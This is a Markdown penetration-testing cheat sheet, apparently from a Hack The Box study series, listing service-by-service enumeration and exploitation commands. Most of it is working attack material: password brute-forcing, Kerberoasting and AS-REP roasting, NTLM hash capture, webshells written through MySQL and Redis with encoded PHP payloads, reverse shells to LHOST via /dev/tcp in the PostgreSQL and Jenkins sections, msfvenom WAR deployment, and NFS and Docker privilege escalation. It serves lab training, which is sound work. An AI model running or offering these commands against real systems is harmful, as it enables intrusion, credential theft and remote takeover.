# 03 — Service Enumeration & Exploitation

Ready-to-run commands for every non-web service you will meet on HTB. Assumes `TARGET`, `LHOST`, `LPORT`, `DOMAIN`, `DC`, and (where relevant) `U` / `P` are exported.

---

## 1. FTP — 21/tcp

```bash
ftp -nv $TARGET                  # user: anonymous / pass: anything
nmap -Pn -p21 -sC -sV --script ftp-anon,ftp-syst,ftp-vsftpd-backdoor $TARGET

# Non-interactive mirror
wget -m ftp://anonymous:anonymous@$TARGET/
lftp -u anonymous, $TARGET

# Brute force
hydra -L web/users.txt -P /usr/share/wordlists/rockyou.txt ftp://$TARGET -f -t 4
```

Look for readable files (source, configs, keys, backups), writable directories, and whether the FTP root maps to a web root (upload a webshell). Check the version for public exploits:

```bash
searchsploit "vsftpd 2.3.4"      # backdoor (MSF: exploit/unix/ftp/vsftpd_234_backdoor)
searchsploit "ProFTPD"           # e.g. mod_copy CVE-2015-3306
```

---

## 2. SSH — 22/tcp

```bash
nc -nv $TARGET 22
nmap -Pn -p22 -sV --script ssh-hostkey,ssh-auth-methods $TARGET

# Found private key
chmod 600 id_rsa
ssh -i id_rsa -o StrictHostKeyChecking=no $U@$TARGET

# Crack a passphrase-protected key
ssh2john id_rsa > web/ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt web/ssh.hash

# Password brute force (lab use)
hydra -L web/users.txt -P /usr/share/wordlists/rockyou.txt ssh://$TARGET -f -t 4
nxc ssh $TARGET -u web/users.txt -p pass.txt --continue-on-success

# Version checks
searchsploit "OpenSSH <version>"
```

Tips: convert/modernize keys with `ssh-keygen -p -m PEM -f id_rsa` if the client complains about format; try the key for every username found; append a key to `~/.ssh/authorized_keys` if you get file write via LFI/RCE.

---

## 3. Telnet — 23/tcp

```bash
nc -nv $TARGET 23
hydra -L web/users.txt -P pass.txt telnet://$TARGET -f -t 4
```

Mostly network devices / IoT-style boxes. Look for banners, default creds, and CLI menus that leak config.

---

## 4. SMTP / POP3 / IMAP — 25, 110, 143, 465, 587, 993, 995

```bash
nc -nv $TARGET 25
# Inside: EHLO test / VRFY user / EXPN list / RCPT TO:<user@domain>

smtp-user-enum -M VRFY -U web/users.txt -t $TARGET
smtp-user-enum -M RCPT -U web/users.txt -t $TARGET -d $DOMAIN
nmap -Pn -p25 --script smtp-commands,smtp-enum-users,smtp-open-relay $TARGET

# Open relay / send mail
swaks --to $U@$DOMAIN --from test@$DOMAIN --server $TARGET --body "test"

# Read mail (when creds exist)
curl -s "imap://$TARGET/" --user "$U:$P"
curl -s "pop3://$TARGET/" --user "$U:$P"
```

Usernames found here become candidates for SSH, web logins, AD spraying, and password-reset abuse.

---

## 5. DNS — 53/tcp+udp

```bash
dig @$TARGET $DOMAIN ANY +noall +answer
dig @$TARGET $DOMAIN AXFR
dig @$TARGET -x $TARGET +short

gobuster dns -d $DOMAIN -r $TARGET:53 \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
dnsrecon -d $DOMAIN -n $TARGET -t std,axfr,brt \
  -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
dnsenum --dnsserver $TARGET $DOMAIN
```

Add every discovered name to `/etc/hosts` and go back to vhost fuzzing in [02-web.md](02-web.md).

---

## 6. NetBIOS — 137/138/139

```bash
nbtscan $TARGET
sudo nmap -Pn -sU -p137 --script nbstat $TARGET
```

Yields NetBIOS names, workgroup/domain, and sometimes logged-in usernames.

---

## 7. RPC / NFS — 111, 135, 2049

```bash
rpcinfo -p $TARGET
showmount -e $TARGET
sudo nmap -Pn -p111 --script nfs-ls,nfs-showmount,nfs-statfs $TARGET

# Mount an export
mkdir -p ~/htb/$MACHINE/nfs
sudo mount -t nfs -o vers=3,nolock $TARGET:/share ~/htb/$MACHINE/nfs
ls -la ~/htb/$MACHINE/nfs
# or: sudo mount -t nfs -o vers=4 $TARGET:/share ~/htb/$MACHINE/nfs
```

**`no_root_squash` privilege escalation:** as root on your Kali, drop a SUID copy of bash into the export, then run it on the target:

```bash
sudo cp /bin/bash ~/htb/$MACHINE/nfs/rootbash
sudo chown root:root ~/htb/$MACHINE/nfs/rootbash
sudo chmod 4755 ~/htb/$MACHINE/nfs/rootbash

# on the target
/share/rootbash -p
```

Clean up afterwards: `sudo umount ~/htb/$MACHINE/nfs`.

---

## 8. SMB — 139/445/tcp

### Unauthenticated enumeration

```bash
smbclient -L //$TARGET/ -N
smbclient -L //$TARGET/ -U 'guest%'
smbmap -H $TARGET -u guest -p '' -r
nxc smb $TARGET -u '' -p '' --shares
nxc smb $TARGET -u guest -p '' --shares --users --groups --local-groups --disks --loggedon-users
enum4linux-ng -A $TARGET | tee web/enum4linux.txt
rpcclient -U "" -N $TARGET
```

Inside `rpcclient`:

```
querydominfo
enumdomusers
enumdomgroups
enumdomains
netshareenumall
netsharegetinfo <share>
getdompwinfo
```

RID brute force if null/guest fails:

```bash
nxc smb $TARGET -u guest -p '' --rid-brute 10000
nmap -Pn -p139,445 -sV -sC --script smb-os-discovery,smb-security-mode,smb2-security-mode,smb-enum-shares,smb-enum-users,smb-vuln-ms17-010 $TARGET
```

### Accessing shares

```bash
smbclient //$TARGET/share -N
smbclient //$TARGET/share -U "$U%$P"

# Non-interactive recursive download
smbclient //$TARGET/share -U "$U%$P" -c 'recurse ON; prompt OFF; mget *'

# Mount locally (optional)
sudo mkdir -p /mnt/share
sudo mount -t cifs //$TARGET/share /mnt/share -o username=$U,password=$P,domain=$DOMAIN,vers=3.0,iocharset=utf8
```

Look for configs, scripts, backups, notes, `.kdbx` files, SSH keys, `Groups.xml`, and anything writable.

### SMB signing & relaying

`nxc smb $TARGET` reports `signing:True/False`; also `nmap --script smb2-security-mode`. When signing is disabled, NTLM relay may be possible (typically paired with Responder/coercion or other hosts):

```bash
# Capture incoming NetNTLMv2 hashes (trigger via UNC path / xp_dirtree / web app)
sudo responder -I tun0 -v
# then crack captured hashes
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt
```

### Serving files over SMB to Windows

```bash
impacket-smbserver share "$(pwd)" -smb2support
# Authenticated variant for modern Windows that blocks guest SMB
impacket-smbserver share "$(pwd)" -smb2support -user htb -password 'Passw0rd!'
```

On the Windows target (cmd):

```cmd
net use \\LHOST\share /user:htb Passw0rd!
copy \\LHOST\share\nc.exe C:\Windows\Temp\nc.exe
```

### SMB vulnerabilities

- **MS17-010 (EternalBlue)** — old Windows; `nmap --script smb-vuln-ms17-010`; MSF `exploit/windows/smb/ms17_010_eternalblue`.
- **SambaCry CVE-2017-7494** — vulnerable Samba + writable share; MSF `exploit/linux/samba/is_known_pipename`, or `searchsploit Samba 4.x`.
- Always confirm the exact Samba/Windows version from `nxc smb $TARGET` or Nmap before firing.

---

## 9. LDAP — 389/636/3268

```bash
# Root DSE (anonymous)
ldapsearch -x -H ldap://$TARGET -s base -b "" namingContexts supportedLDAPVersion defaultNamingContext

# Anonymous bind attempt
ldapsearch -x -H ldap://$TARGET -b "DC=domain,DC=htb" "(objectClass=*)"

# Authenticated dump
ldapsearch -x -H ldap://$DC -D "$U@$DOMAIN" -w "$P" \
  -b "DC=domain,DC=htb" "(objectClass=user)" sAMAccountName memberOf description > web/ldap-users.txt

# Users without Kerberos pre-authentication (AS-REPRoastable)
ldapsearch -x -H ldap://$DC -D "$U@$DOMAIN" -w "$P" -b "DC=domain,DC=htb" \
  "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" sAMAccountName

# LDAPS
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://$DC -D "$U@$DOMAIN" -w "$P" -b "DC=domain,DC=htb" "(objectClass=user)" sAMAccountName

# Tools
ldapdomaindump -u "$DOMAIN\\$U" -p "$P" $DC -o web/ldapdump
nxc ldap $DC -u $U -p $P --users --groups --computers
nxc ldap $DC -u $U -p $P --asreproast web/asrep.txt
nxc ldap $DC -u $U -p $P --kerberoasting web/kerb.txt
```

`DC=domain,DC=htb` = replace with `$DOMAIN` split on dots (e.g. `example.htb` → `DC=example,DC=htb`). `ldapdomaindump` produces `.grep`/`.json`/HTML files — `grep -ri` them for `description`, `info`, `password`, `pwd`.

Full AD workflow: [07-active-directory.md](07-active-directory.md).

---

## 10. Kerberos — 88/tcp+udp

```bash
# Sync time first
sudo ntpdate -u $DC

# Username enumeration
nmap -Pn -p88 -sV --script krb5-enum-users \
  --script-args krb5-enum-users.realm="$DOMAIN",userdb=web/users.txt $DC
kerbrute userenum -d $DOMAIN --dc $DC web/users.txt

# AS-REPRoast (no creds needed)
impacket-GetNPUsers "$DOMAIN/" -usersfile web/users.txt -format hashcat -outputfile web/asrep.txt -dc-ip $DC
hashcat -m 18200 web/asrep.txt /usr/share/wordlists/rockyou.txt
# AES etypes: -m 19800 (etype 17) / -m 19900 (etype 18)

# Kerberoast (needs any domain creds)
impacket-GetUserSPNs "$DOMAIN/$U:$P" -request -dc-ip $DC -outputfile web/kerb.txt
hashcat -m 13100 web/kerb.txt /usr/share/wordlists/rockyou.txt
# AES etypes: -m 19600 (etype 17) / -m 19700 (etype 18)

# Password spraying (check lockout policy first!)
kerbrute passwordspray -d $DOMAIN --dc $DC web/users.txt 'Password123'
```

Full AD workflow: [07-active-directory.md](07-active-directory.md).

---

## 11. WinRM — 5985/5986

```bash
nxc winrm $TARGET -u $U -p $P
nxc winrm $TARGET -u $U -H <NTLM_HASH>

evil-winrm -i $TARGET -u $U -p "$P"
evil-winrm -i $TARGET -u $U -H <NTLM_HASH>
evil-winrm -i $TARGET -S -u $U -p "$P"          # 5986 / SSL
```

Inside `evil-winrm`:

```
upload /local/file C:\Temp\file
download C:\Temp\file /local/path
Invoke-Binary C:\Temp\tool.exe
menu
```

If WinRM is not exposed but you have admin creds on 445, use `impacket-psexec` / `impacket-wmiexec`.

---

## 12. RDP — 3389

```bash
nxc rdp $TARGET -u $U -p $P
sudo nmap -Pn -p3389 --script rdp-ntlm-info,rdp-enum-encryption $TARGET

xfreerdp /v:$TARGET /u:$U /p:"$P" /cert:ignore /dynamic-resolution +clipboard
xfreerdp /v:$TARGET /u:Administrator /pth:<NTHASH> /cert:ignore
rdesktop -u $U -p "$P" $TARGET -r clipboard:CLIPBOARD
```

`/pth` works when restricted admin / pass-the-hash is permitted; if it fails, use WinRM/SMB exec with the hash. Use a shared drive if you need file transfer: `/drive:share,$HOME`.

---

## 13. MSSQL — 1433/tcp

```bash
# Connect (domain auth or local SQL auth)
impacket-mssqlclient "$DOMAIN/$U:$P"@$TARGET -windows-auth
impacket-mssqlclient sa:'Password123'@$TARGET
nxc mssql $TARGET -u sa -p 'Password123' --local-auth

# Brute force
hydra -L web/users.txt -P pass.txt $TARGET mssql -f -t 4
```

Inside `impacket-mssqlclient`:

```sql
SELECT @@version;
SELECT name FROM sys.databases;
SELECT DB_NAME();
enable_xp_cmdshell
xp_cmdshell whoami
```

Manual T-SQL:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- Find users we can impersonate
SELECT DISTINCT b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER;
```

Capture a NetNTLMv2 hash (start `sudo responder -I tun0 -v` first):

```sql
EXEC master..xp_dirtree '\\LHOST\share';
-- crack with: hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

If `xp_cmdshell` stays disabled and you are not sysadmin, look for impersonation, linked servers (`EXEC sp_linkedservers`), and `EXECUTE AS`.

---

## 14. MySQL / MariaDB — 3306/tcp

```bash
mysql -h $TARGET -u root              # try empty password
mysql -h $TARGET -u root -p
mysql -h $TARGET -u $U -p"$P" -e "SHOW DATABASES;"
hydra -L web/users.txt -P pass.txt $TARGET mysql -f -t 4
```

Inside the client:

```sql
SELECT VERSION(); SELECT USER(); SELECT CURRENT_USER();
SHOW DATABASES;
USE appdb; SHOW TABLES;
SELECT * FROM users;
SHOW GRANTS;
SELECT @@secure_file_priv, @@plugin_dir;
```

File read / webshell write (requires FILE privilege and a writable web root):

```sql
SELECT LOAD_FILE('/etc/passwd');
-- Write a PHP cmd webshell using a hex literal:
-- 0x3C3F...3F3E is the PHP one-liner that runs the GET parameter "cmd" through system().
SELECT 0x3C3F7068702073797374656D28245F4745545B27636D64275D293B203F3E INTO OUTFILE '/var/www/html/shell.php';
```

Then: `curl -s "http://$TARGET/shell.php?cmd=id"`.

If `INTO OUTFILE` fails, check `@@secure_file_priv` and whether the directory is writable by the MySQL user. UDF exploitation (`lib_mysqludf_sys`) is a fallback when you have root-level DB access.

---

## 15. PostgreSQL — 5432/tcp

```bash
psql -h $TARGET -U postgres            # try empty password / postgres
PGPASSWORD="$P" psql -h $TARGET -U $U -d postgres
hydra -L web/users.txt -P pass.txt $TARGET postgres -f -t 4
```

Inside `psql`:

```sql
SELECT version(); SELECT current_user;
\l      -- databases
\du     -- roles
\dt     -- tables
\c appdb
```

RCE when superuser (or member of `pg_execute_server_program`):

```sql
SELECT pg_read_file('/etc/passwd');
COPY (SELECT '') TO PROGRAM 'id';
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/LHOST/4444 0>&1"';
```

---

## 16. Redis — 6379/tcp

```bash
redis-cli -h $TARGET
redis-cli -h $TARGET -a "$P"           # when requirepass is set
nmap -Pn -p6379 --script redis-info $TARGET

# Inside
INFO
CONFIG GET dir
KEYS *
TYPE key
GET key
```

**Webshell via RDB save** (know the web root and that Redis can write there):

```bash
redis-cli -h $TARGET CONFIG SET dir /var/www/html
redis-cli -h $TARGET CONFIG SET dbfilename shell.php
# The base64 value decodes to the PHP one-liner (runs ?cmd= through system()):
echo 'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+' | base64 -d | redis-cli -h $TARGET -x SET x
redis-cli -h $TARGET SAVE
curl -s "http://$TARGET/shell.php?cmd=id"
```

**SSH key via RDB save** (target user's `~/.ssh` must exist):

```bash
ssh-keygen -t rsa -f ~/.ssh/htb_redis -N ''
(echo; echo; cat ~/.ssh/htb_redis.pub; echo; echo) > /tmp/redis-key.txt
redis-cli -h $TARGET -x SET sshkey < /tmp/redis-key.txt
redis-cli -h $TARGET CONFIG SET dir /home/$U/.ssh
redis-cli -h $TARGET CONFIG SET dbfilename authorized_keys
redis-cli -h $TARGET SAVE
ssh -i ~/.ssh/htb_redis -o StrictHostKeyChecking=no $U@$TARGET
```

On Redis 6+, `CONFIG SET dir` may be restricted by ACLs; in that case try cron spool (`/var/spool/cron/crontabs` with `dbfilename root` and a cron line payload) or look for credentials in keys.

---

## 17. Memcached — 11211/tcp

```bash
nc -nv $TARGET 11211
# stats
# stats items
# stats cachedump <slab_id> 100
# get <key>
# quit
nmap -Pn -p11211 --script memcached-info $TARGET
memcached-tool $TARGET:11211 display        # if installed
```

Look for cached sessions, credentials, tokens, or serialized objects. If the app stores sessions in Memcached you may be able to forge a session for an admin user.

---

## 18. SNMP — 161/udp

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt $TARGET
snmpwalk -v2c -c public $TARGET
snmpwalk -v1 -c public $TARGET
snmpwalk -v2c -c public $TARGET 1.3.6.1.2.1.25.4.2.1.5     # running process args (often creds!)
snmp-check $TARGET -c public
sudo nmap -Pn -sU -p161 --script snmp-brute,snmp-info,snmp-processes $TARGET
```

Also look at `sysDescr`, hostname, users, installed software, network interfaces, routes, and TCP connections. Process command lines frequently leak passwords.

---

## 19. Rsync — 873/tcp

```bash
rsync -av --list-only rsync://$TARGET/
rsync -av rsync://$TARGET/share/ ./rsync-share/
```

Inspect downloaded files for creds/keys. If the share is writable, consider `authorized_keys`, cron files, or a webshell (`rsync -av file rsync://$TARGET/share/`).

---

## 20. TFTP — 69/udp

```bash
nmap -Pn -sU -p69 --script tftp-enum $TARGET
tftp $TARGET
tftp> get <file>
tftp> put <localfile>
```

Search for config files, backups, firmware, or anything writable.

---

## 21. Docker API — 2375/2376

```bash
curl -s http://$TARGET:2375/version
docker -H tcp://$TARGET:2375 ps -a
docker -H tcp://$TARGET:2375 images

# Host mount → root on host
docker -H tcp://$TARGET:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh
```

If `alpine` is not present locally, pull it or use an image already listed by `images`. Port 2376 is the TLS variant and needs client certs.

---

## 22. Elasticsearch — 9200/tcp

```bash
curl -s http://$TARGET:9200/
curl -s http://$TARGET:9200/_cat/indices?v
curl -s "http://$TARGET:9200/_search?pretty&size=100"
curl -s "http://$TARGET:9200/<index>/_search?pretty&size=1000"

# Default/lazy auth attempts
curl -s -u elastic:changeme http://$TARGET:9200/_cat/indices?v
```

Logs and indices often contain credentials, API keys, or user data.

---

## 23. Tomcat — 8080 / 8009

```bash
curl -sI http://$TARGET:8080/
curl -s http://$TARGET:8080/manager/html -o /dev/null -w '%{http_code}\n'
```

Try manager credentials (`tomcat:tomcat`, `tomcat:s3cret`, `admin:admin`, `manager:manager`, or creds from a leaked `tomcat-users.xml`). Deploy a WAR:

```bash
# attacker
listen 4444
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o web/shell.war

curl -u 'tomcat:tomcat' -F 'file=@web/shell.war' \
  'http://$TARGET:8080/manager/text/deploy?path=/shell&update=true'
curl -s http://$TARGET:8080/shell/
```

AJP 8009 (Ghostcat, CVE-2020-1938): if open, check `searchsploit ghostcat` and the Tomcat version.

---

## 24. Jenkins — 8080 / 50000

```bash
curl -s http://$TARGET:8080/
curl -s http://$TARGET:8080/api/json
curl -s -o /dev/null -w '%{http_code}\n' http://$TARGET:8080/script
```

If the script console is accessible (unauthenticated or with creds):

```groovy
println "id".execute().text
new ProcessBuilder("bash","-c","bash -i >& /dev/tcp/LHOST/4444 0>&1").start()
```

Use the browser UI if available, or POST to `/script`:

```bash
curl -s -X POST --data-urlencode 'script=println("id".execute().text)' http://$TARGET:8080/script
```

---

## 25. Other Services — Quick Hits

| Port | Service | Commands / notes |
|---|---|---|
| 27017 | MongoDB | `mongosh $TARGET:27017` (or `mongo`); then `show dbs`, `use db`, `db.getCollectionNames()`, `db.users.find()`. Often no auth. |
| 5984 | CouchDB | `curl -s http://$TARGET:5984/`, `/_all_dbs`, `/_utils`; old CVE-2017-12635 (admin creation) + CVE-2017-12636 (RCE) — `searchsploit couchdb`. |
| 2181 | Zookeeper | `echo srvr \| nc $TARGET 2181`, `echo conf \| nc $TARGET 2181`, or `zkCli.sh -server $TARGET:2181`. Info leak. |
| 3000 | Grafana | `admin:admin`; `searchsploit grafana`; old plugin path traversal CVEs. |
| 5601 | Kibana | Unauth dashboards / old CVEs; `searchsploit kibana`. |
| 8500 | Consul | `curl -s http://$TARGET:8500/v1/agent/self`; `/v1/catalog/services`; old script-check RCE when ACLs disabled. |
| 8200 | Vault | `curl -s http://$TARGET:8200/v1/sys/health`; needs a token unless misconfigured. |
| 9000 | Portainer | `/api/status`; default/weak admin creds → container exec. |
| 8983 | Apache Solr | `curl -s http://$TARGET:8983/solr/`; old Velocity RCE / config API; `searchsploit solr`. |
| 10000 | Webmin | Default creds; CVE-2019-15107 RCE on old versions; `searchsploit webmin`. |
| 5672/15672 | RabbitMQ | Management UI `guest:guest` on 15672 (if exposed). |
| 61616 | ActiveMQ | Old versions CVE-2023-46604 RCE; `searchsploit activemq`. |
| 3632 | distcc | CVE-2004-2687 daemon RCE; `searchsploit distcc`. |
| 6000 | X11 | `xdpyinfo -display $TARGET:0`; `xwd -root -display $TARGET:0 -out screen.xwd` (unauth X server). |
| 1099 | Java RMI | `searchsploit "Java RMI"`; `rmg` / `ysoserial` JRMPClient chains. |
| 5005 | JDWP | Java debug exposed; `searchsploit JDWP` / `jdwp-shellifier`. |
| 8000/8080 | Generic HTTP | Back to [02-web.md](02-web.md) and fuzz. |

---

## 26. Service Enumeration Sanity Check

Before leaving any service, confirm you answered:

- [ ] Exact product + version (verified from banner, not only Nmap)
- [ ] Anonymous/guest/empty-password access tested
- [ ] Default credentials tried
- [ ] Files/contents downloaded and inspected
- [ ] Writable locations checked
- [ ] Known CVEs / `searchsploit` checked
- [ ] Any usernames/credentials/hashes saved in notes and tried everywhere else
- [ ] UDP variants checked for UDP-capable services

Next: [04-foothold-and-shells.md](04-foothold-and-shells.md)
